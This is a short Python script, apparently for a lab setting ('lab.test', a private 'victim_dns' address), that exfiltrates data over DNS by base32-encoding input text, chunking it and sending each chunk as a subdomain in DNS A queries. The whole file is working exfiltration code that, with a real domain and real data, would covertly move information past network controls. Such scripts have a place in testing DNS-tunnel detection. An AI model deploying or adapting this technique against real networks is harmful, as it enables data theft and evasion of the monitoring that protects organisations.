#!/usr/bin/env python3
import base64
import time
import dns.message
import dns.query

victim_dns = "192.168.20.10"
domain_suffix = "lab.test"

def chunk_encode(data, chunk_size=20):
    encoded = base64.b32encode(data).decode().rstrip("=").lower()
    return [encoded[i:i+chunk_size] for i in range(0, len(encoded), chunk_size)]

secret_text = input("Enter the message to exfiltrate: ")
secret = secret_text.encode()

chunks = chunk_encode(secret)
print(f"Sending {len(chunks)} DNS queries to exfiltrate data")

for i, chunk in enumerate(chunks):
    qname = f"{chunk}.{i}.{domain_suffix}"
    q = dns.message.make_query(qname, "A")
    try:
        dns.query.udp(q, victim_dns, timeout=2)
        print(f"Sent chunk {i}: {qname}")
    except Exception as e:
        print(f"Failed chunk {i}: {e}")
    time.sleep(0.3)

print("Exfiltration complete")